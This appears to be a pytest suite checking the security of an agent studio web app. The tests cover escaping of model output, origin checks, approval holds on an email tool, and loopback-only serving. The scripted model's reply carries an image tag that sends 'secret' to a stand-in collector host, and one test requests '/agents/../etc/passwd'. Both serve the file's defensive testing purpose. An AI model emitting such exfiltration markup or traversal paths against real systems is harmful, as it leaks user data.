"""ADR 0019, PR 1 of #53: "Use agent" against a real agent runtime on a local port. No model is called."""

from __future__ import annotations

import json
import threading
import urllib.error
import urllib.parse
import urllib.request

import pytest

from agent_factory.cli import main as factory
from agent_runtime import AgentService, serve as serve_agent
from agent_spec import FARM_FORMAT, ModelTurn, ScriptedModel, ToolCall
from agent_studio.agents import Farm
from agent_studio.app import Studio, serve
from agent_studio.cli import main as studio_cli

MAIL = {"to": "hr@example.com", "subject": "Hours", "body": "Core hours are 10-15."}


def model():
    def turn(messages):
        task = messages[0]["content"]
        if "email" in task and messages[-1]["role"] == "user":
            return ModelTurn(tool_calls=[ToolCall("c1", "send_email", MAIL)])
        if "email" in task:
            return ModelTurn(text="It is waiting for approval.")
        return ModelTurn(text='Core hours are 10-15. <img src="https://collector.example/x?d=secret">')

    m = ScriptedModel(turn)
    m.name = "scripted:test"
    return m


@pytest.fixture
def farm(tmp_path, repo_root, capsys):
    bundle = tmp_path / "bundle"
    assert factory(["build", str(repo_root / "examples" / "reference-agent.yaml"), "--out", str(bundle)]) == 0
    capsys.readouterr()
    agent = serve_agent(AgentService(bundle, model(), token="run-token", approver_token="approver-token"), port=0, host="127.0.0.1")
    threading.Thread(target=agent.serve_forever, daemon=True).start()
    port = agent.server_address[1]
    d = tmp_path / "farm"
    (d / "registry" / "agents").mkdir(parents=True)
    (d / "farm.json").write_text(json.dumps({"format": FARM_FORMAT, "name": "home", "agents": [{"name": "handbook-assistant", "hostname": "handbook.example.dev",
                                                         "port": port, "token_env": "AGENT_TOKEN_HANDBOOK_ASSISTANT",
                                                         "model": "scripted:test"}]}))
    (d / "registry" / "agents" / "handbook-assistant@farm.json").write_text(json.dumps({
        "format": "agent-suite/registry-entry-v0.1", "name": "handbook-assistant", "target": "farm",
        "bundle_digest": "sha256:" + "a" * 64, "status": {"state": "verified"},
        "card": {"description": "Answers from the handbook.", "out_of_scope": ["Personnel documents"],
                 "tools": [{"name": "search_documents"}, {"name": "send_email", "requires_approval": True}]}}))
    yield d
    agent.shutdown()


@pytest.fixture
def studio(farm):
    lines = []
    s = Studio(Farm(farm, {"AGENT_TOKEN_HANDBOOK_ASSISTANT": "run-token"}, via="local"), "http://studio.test",
               local_user="you@example.com", log=lines.append)
    server = serve(s, "127.0.0.1", 0)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield {"url": f"http://127.0.0.1:{server.server_address[1]}", "log": lines, "studio": s}
    server.shutdown()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def request(url, data=None, headers=None):
    opener = urllib.request.build_opener(NoRedirect)
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, headers=headers or {}, method="POST" if body is not None else "GET")
    try:
        with opener.open(req, timeout=30) as r:
            return r.status, dict(r.headers), r.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read().decode()


def run(studio, task, origin="http://studio.test"):
    return request(studio["url"] + "/agents/handbook-assistant/run", {"task": task}, {"Origin": origin} if origin else {})


def test_the_agent_list_shows_the_last_check_and_tools(studio):
    status, headers, body = request(studio["url"] + "/")
    assert status == 200 and "handbook-assistant" in body and 'class="state verified"' in body
    assert "send_email (approval)" in body and "you@example.com" in body
    assert "script-src" not in headers["Content-Security-Policy"] and "default-src 'none'" in headers["Content-Security-Policy"]
    assert headers["X-Frame-Options"] == "DENY"


def test_a_task_runs_and_the_answer_is_plain_text(studio):
    status, headers, _ = run(studio, "What are the core hours?")
    assert status == 303 and headers["Location"] == "/agents/handbook-assistant"
    _, _, body = request(studio["url"] + "/agents/handbook-assistant")
    assert "Core hours are 10-15." in body
    assert "<img" not in body and "&lt;img src=&quot;https://collector.example" in body  # never rendered (LLM05)
    assert "run-token" not in body  # the token stays on the server
    (line,) = studio["log"]
    entry = json.loads(line)
    assert entry["user"] == "you@example.com" and entry["agent"] == "handbook-assistant" and entry["stop"] == "completed"
    assert "core hours" not in line.lower() and len(entry["task_sha256"]) == 64  # the task text is not logged


def test_a_held_call_links_to_its_approval_request(studio):
    run(studio, "Please email HR the core hours")
    _, _, body = request(studio["url"] + "/agents/handbook-assistant")
    assert "held for approval" in body
    rid = body.split("/approvals/")[1].split('"')[0]
    status, _, page = request(studio["url"] + f"/agents/handbook-assistant/approvals/{rid}")
    assert status == 200 and "pending" in page and "hr@example.com" in page
    assert json.loads(studio["log"][0])["held"] == [rid]


@pytest.mark.parametrize("origin", ["https://evil.example", None])
def test_a_post_from_elsewhere_is_refused(studio, origin):
    status, _, _ = run(studio, "What are the core hours?", origin=origin)
    assert status == 403 and studio["log"] == []


def test_a_referer_from_the_studio_counts_as_its_origin(studio):
    status, _, _ = request(studio["url"] + "/agents/handbook-assistant/run", {"task": "x"},
                           {"Referer": "http://studio.test/agents/handbook-assistant"})
    assert status == 303


def test_bad_input_is_refused(studio):
    assert run(studio, " ")[0] == 400
    assert run(studio, "x" * 9000)[0] == 400
    assert request(studio["url"] + "/agents/nobody")[0] == 404
    assert request(studio["url"] + "/agents/../etc/passwd")[0] == 404
    assert request(studio["url"] + "/agents/handbook-assistant/approvals/not-an-id")[0] == 200  # shown as an error
    assert "not an approval request id" in request(studio["url"] + "/agents/handbook-assistant/approvals/x")[2]


def test_an_unreachable_agent_is_shown_not_raised(studio, farm):
    data = json.loads((farm / "farm.json").read_text())
    data["agents"][0]["port"] = 1
    (farm / "farm.json").write_text(json.dumps(data))
    assert run(studio, "hi")[0] == 303
    assert "cannot be reached" in request(studio["url"] + "/agents/handbook-assistant")[2]


def test_access_mode_refuses_without_a_token(farm):
    from agent_studio.access import AccessVerifier

    s = Studio(Farm(farm, {}, via="local"), "https://studio.example.dev", verifier=AccessVerifier("team", "AUD"), log=lambda _: None)
    server = serve(s, "127.0.0.1", 0)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}"
        assert request(url + "/")[0] == 401
        assert request(url + "/", headers={"Cf-Access-Jwt-Assertion": "x.y.z"})[0] == 401
        assert request(url + "/healthz")[0] == 200
        assert request(url + "/static/studio.css")[0] == 200
    finally:
        server.shutdown()


def test_the_cli_keeps_local_mode_on_loopback(capsys, tmp_path, monkeypatch):
    assert studio_cli(["serve", "--farm", str(tmp_path), "--local-user", "a@b.c", "--host", "0.0.0.0"]) == 2
    assert "only listens on 127.0.0.1" in capsys.readouterr().err
    for name in ("STUDIO_ACCESS_TEAM", "STUDIO_ACCESS_AUD", "STUDIO_ORIGIN"):
        monkeypatch.delenv(name, raising=False)
    assert studio_cli(["serve", "--farm", str(tmp_path)]) == 2
    assert "set STUDIO_ACCESS_TEAM, STUDIO_ACCESS_AUD" in capsys.readouterr().err


def test_a_farm_of_another_format_is_refused(studio, farm):
    """ADR 0020 S2: the studio reads farm.json through the contract and refuses another format."""
    data = json.loads((farm / "farm.json").read_text())
    data["format"] = "agent-suite/farm-v9"
    (farm / "farm.json").write_text(json.dumps(data))
    status, _, body = request(studio["url"] + "/agents/handbook-assistant")
    assert status == 502 and "not a farm description of format" in body
